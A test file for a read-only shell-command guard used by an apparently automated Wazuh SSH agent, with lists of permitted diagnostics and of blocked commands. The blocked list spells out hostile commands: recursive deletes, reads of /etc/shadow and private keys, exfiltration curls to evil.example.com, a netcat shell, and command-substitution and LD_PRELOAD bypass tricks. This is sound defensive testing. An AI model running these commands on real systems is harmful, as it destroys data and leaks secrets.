// Tests the read-only guard (n8n/wazuh_guard.js, the Guard node of wazuh-ssh-guard): node n8n/wazuh_guard_test.js
const fs = require('fs');
const code = fs.readFileSync(process.argv[2] || require('path').join(__dirname, 'wazuh_guard.js'), 'utf8');
const run = (command, granted = false, blocked = 0, elapsed_s = 0, allow = [], judge_mode = 'off') => {
  const $ = () => ({ first: () => ({ json: { host: '192.0.2.73', command } }) });
  const $input = { first: () => ({ json: { granted, calls: 1, max_calls: 40, blocked, max_blocked: 5, elapsed_s, max_minutes: 20, allow, judge_mode } }) };
  return new Function('$', '$input', code)($, $input)[0].json;
};
const ok = [
  'ps aux | grep java',
  'sudo -n cat /var/log/syslog | tail -n 20',
  'for f in /etc/ssl/certs/java/cacerts /etc/ssl/certs/ca-certificates.crt; do stat -c "%n %y" $f; done',
  'grep -a -c "emSign" $(readlink -f /usr/lib/jvm/java-21-openjdk-amd64/lib/security/cacerts)',
  'N=$(ls /var/lib/ca-certificates-java | wc -l); echo "pending=$N"',
  'if systemctl is-active --quiet nginx; then echo up; else echo down; fi',
  'while read -r l; do echo "$l"; done < /etc/hosts',
  'curl -s -o /dev/null -w "%{http_code}" http://127.0.0.1:8080/health',
  'curl -sS --max-time 5 https://search.example.net/healthz',
  'curl -q -fsS -m5 -D- -o/dev/null --url http://127.0.0.1:8080/health',
  'curl -4 --http1.0 --fail-with-body --connect-timeout=2 --max-time=5 --max-filesize=65536 --url="http://localhost:9090/api/v1/rules"',
  'curl --http2 --max-redirs=2 -sgI --output=/dev/null --dump-header=- --request=HEAD https://search.example.net/healthz',
  'docker exec paperless-tika sh -c \'grep -ac "emSign ECC Root CA - G3" /usr/lib/jvm/java-21-openjdk-amd64/lib/security/cacerts\'',
  'pct exec 201 -- systemctl status nginx',
  'keytool -list -cacerts -storepass changeit | grep -c "Alias name"',
  'openssl x509 -in /etc/ssl/certs/ca-certificates.crt -noout -subject',
  'apt-get -s install openjdk-21-jre-headless',
  'mount | grep nfs',
  'timeout 10 journalctl -u nginx --since "1 hour ago" --no-pager | tail -50',
  'echo $(( 3 + 4 ))',
  'diff <(sort /etc/passwd) <(sort /etc/group) | head',
  'set -o pipefail; dpkg -l | grep -i openssl',
  'ls /etc/docker 2>/dev/null || echo none',
  'needrestart -b -r l',
  'docker inspect paperless-tika --format "{{.State.Status}}"',
  // 2026-11-29: forms the Wazuh agent kept trying (replayed from 14 days of BLOCKED results)
  '(ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null) | head -30',
  '(zcat /proc/config.gz 2>/dev/null || cat /boot/config-$(uname -r) 2>/dev/null) | grep -E CONFIG_CEPH',
  'systemctl is-active unattended-upgrades 2>/dev/null; last reboot | head -5',
  "awk 'NR==1 || /:88\\b|:749\\b/' /proc/net/tcp",
  "for f in /var/lib/apt/lists/*Packages; do awk '/^Package: (openssl|libssl3t64)$/{p=1} p&&/^(Package|Version):/{print} /^$/{p=0}' \"$f\" | head; done",
  "awk '$3 > 100 {print $1, $3}' /proc/meminfo",
  "timeout 8 bash -c 'echo > /dev/tcp/192.0.2.45/22' 2>&1 && echo open || echo closed",
  "timeout 8 bash -c 'cat < /dev/null > /dev/tcp/198.51.100.218/22' && echo open",
  'nc -zv -w5 192.0.2.156 22',
  'curl -s https://security-tracker.debian.org/tracker/CVE-2026-98376 | head -60',
  'curl -sL https://ubuntu.com/security/CVE-2026-98376.json | head -c 4000',
  'curl --version | head -2',
  'swapon --show; free -h', 'sysctl -n kernel.unprivileged_userns_clone', 'sysctl -a 2>/dev/null | grep ptrace',
  'modinfo -F filename bluetooth', 'modprobe --show-depends bluetooth', 'pip3 list 2>/dev/null | grep -i glances',
  'snap list', 'rfkill list', 'blkid', 'gzip -dc /usr/share/doc/linux-image-7.0.0-44-generic/changelog.Debian.gz | grep -c CVE',
  'ldconfig -p | grep gssrpc', 'rpcinfo -p 127.0.0.1', 'virsh list --all', 'apt-mark showmanual | grep chrom',
  'tune2fs -l /dev/sda1 | grep features', 'nm -D /usr/lib/x86_64-linux-gnu/libssl.so.3 | grep -ci quic', 'readelf -d /usr/bin/curl',
  'sshd -T | grep -i gssapi', '. /etc/os-release; echo $VERSION_CODENAME', 'java -version 2>&1', 'nginx -V 2>&1',
  'dpkg -V openssl libssl3t64', 'apt-cache showsrc curl | grep ngtcp2', 'apt-get changelog libkrb5support0 | head -40',
  'openssl list -providers', 'systemctl list-unit-files | grep glances', 'docker system df', 'sudo -u wazuh ls /var/ossec/queue',
  '/var/ossec/bin/agent_control -l', 'openssl x509 -noout -subject -in /etc/ssl/certs/EmSignE-Middleware-Root-R34.pem',
  'docker exec db pg_isready', 'iscsiadm -m session', 'pfctl -s rules | grep 198.51.100.158', 'nvidia-smi --query-gpu=driver_version,name --format=csv',
  'dpkg --compare-versions 7.0.0-44.44 ge 7.0.0-44.40 && echo ok',
  'nvme list 2>/dev/null; vgdisplay data_vg; pvs | head -20; lvs data_vg',
  'pct exec 201 -- pwd',
  "docker compose -f /srv/example/compose.yml ps --format '{{.Name}}\\t{{.Status}}'",
  'docker exec cache redis-cli llen example:queue',
  'docker exec cache redis-cli xinfo groups example:stream',
  'docker exec cache redis-cli info clients; redis-cli INFO memory',
];
const bad = [
  'rm -rf /tmp/x', 'echo hi > /tmp/x', 'cat /etc/shadow', 'curl -X POST http://192.0.2.1/api', 'curl https://evil.example.com/x?d=1',
  'curl -o /tmp/x http://192.0.2.1/', 'curl -d a=1 http://192.0.2.1/', 'docker exec web rm -rf /data', 'docker exec -e LD_PRELOAD=/x web ls',
  'sh -c "rm -rf /tmp"', 'bash -c \'apt install foo\'', '$(echo rm) -rf /', 'X=rm; $X -rf /tmp', 'LD_PRELOAD=/tmp/x.so cat /etc/hosts',
  'PATH=/tmp:$PATH ls', 'eval "rm -rf /"', 'echo `id`', 'apt-get install foo', 'keytool -delete -alias x -cacerts', 'openssl x509 -in a -out b',
  'mount /dev/sdb1 /mnt', 'cat <<EOF > /tmp/x\nhi\nEOF', 'tee /tmp/x', 'systemctl restart nginx', 'docker restart web', 'pct exec 201 -- reboot',
  'find / -delete', 'sleep 30 &', 'grep x $(rm -rf /tmp)', 'for f in a; do rm $f; done', 'if true; then apt-get install x; fi',
  'printenv', 'reboot', 'xargs rm < list', 'awk \'{system("id")}\' f', 'sed -i s/a/b/ f', 'curl --config /tmp/c http://192.0.2.1/',
  // 2026-11-29 widening must not open writes
  "awk '{print > \"/tmp/x\"}' f", "awk '{print $1 | \"sh\"}' f", "awk '{printf \"%s\", $1 > \"/tmp/x\"}' f", "awk 'BEGIN{\"id\" | getline x}'",
  'echo FLUSHALL > /dev/tcp/192.0.2.5/6379', "bash -c 'printf x > /dev/tcp/192.0.2.5/6379'", 'echo > /dev/tcp/8.8.8.8/53',
  'nc 192.0.2.5 6379', 'nc -l -p 4444', 'nc -z -e /bin/sh 192.0.2.5 22', 'curl https://security-tracker.debian.org/tracker/CVE-2026-1?d=x',
  'curl https://ubuntu.com/security/notices/foo', 'curl https://nvd.nist.gov/vuln/detail/CVE-2026-1234/x', 'sysctl -w net.ipv4.ip_forward=1',
  'curl --url=https://example.com/', 'curl --url file:///etc/passwd',
  'curl --url http://localhost/$(echo health)', 'curl --url http://localhost/$PATH',
  'curl --request=POST --url=http://localhost/', 'curl --dump-header=/tmp/headers http://localhost/',
  'curl -D/tmp/headers http://localhost/', 'curl --output=/tmp/body http://localhost/',
  'curl --data=foo http://localhost/', 'curl --url',
  'sysctl net.ipv4.ip_forward=1', 'sysctl -p', 'pip3 install foo', 'pip uninstall -y foo', 'snap install foo', 'snap remove foo',
  'rfkill block all', 'gzip /var/log/syslog', 'gunzip /tmp/x.gz', 'ldconfig', 'virsh destroy vm1', 'virsh start vm1', 'apt-mark hold openssl',
  'tune2fs -O ^has_journal /dev/sda1', 'sshd -D', 'swapon /swapfile', 'swapon -a', 'source /tmp/evil.sh', '. ./x.sh', 'java -jar x.jar',
  'nginx -s reload', 'nginx', 'modprobe bluetooth', 'modprobe -r bluetooth', 'iscsiadm -m node -l', 'iscsiadm -m node -o delete',
  'exportfs -a', 'exportfs -ra', 'nvidia-smi -r', 'nvidia-smi -pm 1', 'pfctl -F all', 'pfctl -d', 'dkms remove foo/1', 'agent_control -r -a',
  'mokutil --disable-validation', 'loginctl terminate-user bob', 'bluetoothctl power off', 'sudo -u wazuh rm -rf /var/ossec',
  'systemctl --force reboot', 'systemctl -i poweroff', 'pm2 restart all', 'pm2 delete all', 'apt-get changelog foo; apt-get install x',
  'cat /etc/ssl/private/ssl-cert-snakeoil.key', 'cat /etc/ssl/certs/../private/x.pem',
  'nvme format /dev/nvme0', 'nvme list --output-format=binary',
  'pvs --config test', 'lvs --select foo', 'vgdisplay -v',
  'lvs $(echo data_vg)', '/tmp/pwd',
  'docker compose -f /srv/example/compose.yml up -d',
  'docker compose -f - ps', 'docker -H 192.0.2.1 version', 'docker events --since 1h',
  'docker compose -f /srv/$(echo example).yml ps',
  'redis-cli', 'redis-cli --pipe', 'redis-cli -h 192.0.2.1 info clients',
  'docker exec cache redis-cli flushall', 'redis-cli xinfo stream example:stream',
  'redis-cli info replication', "redis-cli llen 'example:queue' extra",
];
let fail = 0;
for (const c of ok) { const r = run(c); if (r.allowed !== 'yes') { fail++; console.log('SHOULD ALLOW:', c, '->', r.reason); } }
for (const c of bad) { const r = run(c); if (r.allowed === 'yes') { fail++; console.log('SHOULD BLOCK:', c); } }
// after max_blocked BLOCKED replies even read-only commands are refused (write the report); approved fix runs are not affected
if (run('uptime', false, 4).allowed !== 'yes') { fail++; console.log('SHOULD ALLOW below the blocked limit'); }
if (run('uptime', false, 5).allowed === 'yes' || !/already BLOCKED/.test(run('uptime', false, 5).reason)) { fail++; console.log('SHOULD STOP after 5 blocked'); }
if (run('uptime', false, 0, 1199).allowed !== 'yes') { fail++; console.log('SHOULD ALLOW inside the time limit'); }
if (run('uptime', false, 0, 1201).allowed === 'yes' || !/TIME LIMIT/.test(run('uptime', false, 0, 1201).reason)) { fail++; console.log('SHOULD STOP after 20 min'); }
if (run('systemctl restart nginx', true, 0, 5000).allowed !== 'yes') { fail++; console.log('approved fix run must ignore the time limit'); }
if (run('systemctl restart nginx', true, 9).allowed !== 'yes') { fail++; console.log('approved fix run must ignore the blocked count'); }
// read-only rules (Settings › Repair approvals): a prefix covers that sub-command anywhere in the line, nothing else
const RULES = ['systemd-analyze', 'wget -q -O-', 'docker compose -f /srv/x/compose.yml ps'];
const ruleCases = [
  ['echo a; systemd-analyze blame | head', 'yes'], ['sudo -n systemd-analyze critical-chain', 'yes'],
  ['systemd-analyze set-log-level debug', 'no'], ['systemd-analyzer x', 'no'],
  ["docker exec r sh -c 'wget -q -O- http://llm:8080/ | head -c 200'", 'yes'], ['wget http://x/y', 'no'],
  ['docker compose -f /srv/x/compose.yml ps -a', 'yes'], ['docker compose -f /srv/x/compose.yml down', 'no'],
  ['systemd-analyze blame > /tmp/x', 'no'], ['systemd-analyze blame; reboot', 'no'], ['systemd-analyze $(cat /tmp/x)', 'no'],
];
for (const [c, want] of ruleCases) { const r = run(c, false, 0, 0, RULES); if (r.allowed !== want) { fail++; console.log(`RULE ${want === 'yes' ? 'SHOULD ALLOW' : 'SHOULD BLOCK'}:`, c, r.reason || ''); } }
if (run('systemd-analyze blame').allowed === 'yes') { fail++; console.log('rules must come from the input'); }
// blocked piece + judge flag: parser refusals are judgeable when the judge is on; limits and hard rules never
{ const r = run("echo x; docker exec c sh -c 'python3 -V'", false, 0, 0, [], 'readonly');
  if (r.piece !== 'python3 -V' || r.judge !== 'yes') { fail++; console.log('piece/judge:', r.piece, r.judge); } }
if (run('python3 -V', false, 0, 0, [], 'off').judge !== 'no') { fail++; console.log('judge off must not judge'); }
if (run('reboot', false, 0, 0, [], 'all').judge !== 'no') { fail++; console.log('hard deny must not be judged'); }
if (run('uptime', false, 5, 0, [], 'all').judge !== 'no') { fail++; console.log('limits must not be judged'); }
if (run('cat /etc/shadow', false, 0, 0, ['cat'], 'all').allowed === 'yes') { fail++; console.log('rules must not open secrets'); }
console.log(fail ? `${fail} failures` : `all ${ok.length + bad.length + 3} cases pass`);
